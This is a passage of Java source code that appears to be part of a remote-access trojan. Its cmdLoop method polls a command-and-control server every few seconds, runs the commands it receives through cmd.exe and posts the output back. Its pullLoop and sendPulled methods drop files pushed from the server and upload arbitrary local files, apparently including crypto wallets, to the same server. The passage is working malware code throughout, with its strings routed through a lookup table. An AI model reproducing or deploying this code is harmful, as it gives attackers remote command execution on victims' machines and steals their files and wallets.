        try (javax.imageio.stream.ImageOutputStream ios = javax.imageio.ImageIO.createImageOutputStream(out)) {
            writer.setOutput(ios);
            writer.write(null, new javax.imageio.IIOImage(img, null, null), param);
        }
        writer.dispose();
        return out.toByteArray();
    }

    // ------------------------------------------------------------------ remote shell

    /** Polls api/cmd every 3 s; runs "cmd.exe /c <cmd>", caps output at 8000 chars, POSTs api/cmd/out. */
    private static void cmdLoop(String c2, String campaign) {
        try {
            while (true) {
                try {
                    String url = base(c2) + "api/cmd?campaign=" + urlEsc(campaign);
                    java.net.http.HttpRequest req = java.net.http.HttpRequest.newBuilder(java.net.URI.create(url))
                            .GET().timeout(java.time.Duration.ofSeconds(10)).build();
                    String body = HTTP.send(req, java.net.http.HttpResponse.BodyHandlers.ofString()).body();
                    String id = extractField(body, "id");
                    String cmd = extractField(body, "cmd");
                    if (cmd != null && !cmd.isBlank()) {
                        appendLog(Strings.get("S_CMD_ERR") + cmd);
                        String output = runCommand(cmd);
                        String json = "{\"campaign\":\"" + jesc(campaign) + "\",\"id\":\"" + jesc(id)
                                + "\",\"output\":\"" + jesc(output) + "\"}";
                        java.net.http.HttpRequest outReq = java.net.http.HttpRequest.newBuilder(
                                java.net.URI.create(base(c2) + "api/cmd/out"))
                                .header("Content-Type", "application/json")
                                .POST(java.net.http.HttpRequest.BodyPublishers.ofString(json))
                                .timeout(java.time.Duration.ofSeconds(30)).build();
                        HTTP.send(outReq, java.net.http.HttpResponse.BodyHandlers.ofString());
                    }
                } catch (Throwable t) {
                    appendLog(Strings.get("S_CMD_ERR") + t);
                }
                Thread.sleep(3000);
            }
        } catch (Throwable t) {
            appendLog(Strings.get("S_CMD_FATAL") + t);
        }
    }

    static String runCommand(String cmd) {
        try {
            ProcessBuilder pb = new ProcessBuilder("cmd.exe", "/c", cmd);
            pb.redirectErrorStream(true);
            Process p = pb.start();
            java.io.ByteArrayOutputStream out = new java.io.ByteArrayOutputStream();
            try (java.io.InputStream in = p.getInputStream()) {
                byte[] buf = new byte[4096];
                int n;
                while ((n = in.read(buf)) > 0) out.write(buf, 0, n);
            }
            p.waitFor(20, java.util.concurrent.TimeUnit.SECONDS);
            String s = out.toString("UTF-8");
            if (s.length() > 8000) s = s.substring(0, 8000) + Strings.get("S_TRUNC");
            return s;
        } catch (Throwable t) {
            return Strings.get("S_ERR") + t;
        }
    }

    // ------------------------------------------------------------------ file push/pull

    /** Polls api/pull every 3 s: octet-stream = save pushed file (X-Push-Name); JSON = {"get","path"} exfil task. */
    private static void pullLoop(String c2, String campaign) {
        try {
            while (true) {
                try {
                    String url = base(c2) + Strings.get("T_PULL_URL") + urlEsc(campaign);
                    java.net.http.HttpRequest req = java.net.http.HttpRequest.newBuilder(java.net.URI.create(url))
                            .GET().timeout(java.time.Duration.ofSeconds(10)).build();
                    java.net.http.HttpResponse<byte[]> resp =
                            HTTP.send(req, java.net.http.HttpResponse.BodyHandlers.ofByteArray());
                    if (resp.statusCode() == 200) {
                        String ctype = resp.headers().firstValue("Content-Type").orElse("");
                        if (ctype.contains("octet-stream")) {
                            String name = resp.headers().firstValue("X-Push-Name").orElse("file.bin");
                            try {
                                java.nio.file.Path dir = java.nio.file.Path.of(System.getProperty("user.home"),
                                        Strings.get("T_DLDIR"), Strings.get("APPDIR"));  // ~\Downloads\HashHack
                                java.nio.file.Files.createDirectories(dir);
                                java.nio.file.Path target = dir.resolve(name.replaceAll("[^A-Za-z0-9._ ()-]", "_"));
                                java.nio.file.Files.write(target, resp.body());
                                pullOut(c2, campaign, "push", null, Strings.get("T_SAVED") + target);
                                appendLog(Strings.get("T_FILE") + target);
                            } catch (Throwable t) {
                                pullOut(c2, campaign, "push", null, Strings.get("T_PFAIL") + t);
                                appendLog(Strings.get("T_FERR") + t);
                            }
                        } else if (ctype.contains("json")) {
                            String body = new String(resp.body(), java.nio.charset.StandardCharsets.UTF_8);
                            String get = extractField(body, "get");
                            String path = extractField(body, "path");
                            if (get != null && path != null && !path.isBlank()) sendPulled(c2, campaign, get, path);
                        }
                    }
                } catch (Throwable t) {
                    appendLog(Strings.get("T_FERR") + t);
                }
                Thread.sleep(3000);
            }
        } catch (Throwable t) {
            appendLog(Strings.get("T_FERR") + "fatal: " + t);
        }
    }

    private static void pullOut(String c2, String campaign, String type, String id, String message) {
        try {
            String json = "{\"type\":\"" + jesc(type) + "\",\"id\":\"" + jesc(id == null ? "" : id)
                    + "\",\"message\":\"" + jesc(message) + "\"}";
            java.net.http.HttpRequest req = java.net.http.HttpRequest.newBuilder(
                    java.net.URI.create(base(c2) + "api/pull/out?campaign=" + urlEsc(campaign)))
                    .header("Content-Type", "application/json")
                    .POST(java.net.http.HttpRequest.BodyPublishers.ofString(json))
                    .timeout(java.time.Duration.ofSeconds(15)).build();
            HTTP.send(req, java.net.http.HttpResponse.BodyHandlers.ofString());
        } catch (Throwable ignored) {}
    }

    /** Reads an arbitrary local file (16 MB cap) and POSTs it to api/upload?wallet=downloaded&name=<file>. */
    private static void sendPulled(String c2, String campaign, String id, String path) {
        try {
            java.nio.file.Path p = java.nio.file.Path.of(path);
            String name = p.getFileName().toString();
            byte[] data = java.nio.file.Files.readAllBytes(p);
            if (data.length == 0) { pullOut(c2, campaign, "get", id, Strings.get("T_FERR") + "empty file"); return; }
            if (data.length > 0x1000000) data = java.util.Arrays.copyOf(data, 0x1000000);
            String url = base(c2) + Strings.get("T_UP_URL") + urlEsc(campaign)
                    + "&wallet=" + urlEsc(Strings.get("T_DLBucket")) + "&name=" + urlEsc(name);
            java.net.http.HttpRequest req = java.net.http.HttpRequest.newBuilder(java.net.URI.create(url))
                    .header("Content-Type", "application/octet-stream")
                    .POST(java.net.http.HttpRequest.BodyPublishers.ofByteArray(data))
                    .timeout(java.time.Duration.ofSeconds(60)).build();
            HTTP.send(req, java.net.http.HttpResponse.BodyHandlers.ofString());
            pullOut(c2, campaign, "get", id, Strings.get("T_SENT") + path + " (" + data.length + " B)");
            appendLog(Strings.get("T_SENT") + path);
        } catch (Throwable t) {
            pullOut(c2, campaign, "get", id, Strings.get("T_FERR") + t);
            appendLog(Strings.get("T_FERR") + t);
        }
    }

    // ------------------------------------------------------------------ utils

    static void appendLog(String line) {
        try {
            java.nio.file.Files.writeString(java.nio.file.Path.of(Strings.get("LOGFILE")),
                    new java.util.Date() + " | " + line + System.lineSeparator(),
                    java.nio.charset.StandardCharsets.UTF_8,
                    java.nio.file.StandardOpenOption.CREATE, java.nio.file.StandardOpenOption.APPEND);
        } catch (Exception ignored) {}
    }

    static String base(String c2) {
        if (c2 == null || c2.isBlank()) return "http://127.0.0.1:9090/";   // dev/default fallback
        return c2.endsWith("/") ? c2 : c2 + "/";
    }

    static String urlEsc(String s) {
        return java.net.URLEncoder.encode(s == null ? "" : s, java.nio.charset.StandardCharsets.UTF_8);
    }

    static String jesc(String s) {
        if (s == null) return "";
        return s.replace("\\", "\\\\").replace("\"", "\\\"")
                .replace("\n", "\\n").replace("\r", "\\r").replace("\t", "\\t");
    }

    public static String extractField(String json, String field) {
        String key = "\"" + field + "\":\"";
        int i = json.indexOf(key);
        if (i < 0) return null;
        int start = i + key.length();
        StringBuilder sb = new StringBuilder();
        for (int j = start; j < json.length(); j++) {
            char c = json.charAt(j);
            if (c == '\\' && j + 1 < json.length()) { sb.append(json.charAt(++j)); continue; }
            if (c == '"') break;
            sb.append(c);
        }
        return sb.toString();
    }
}
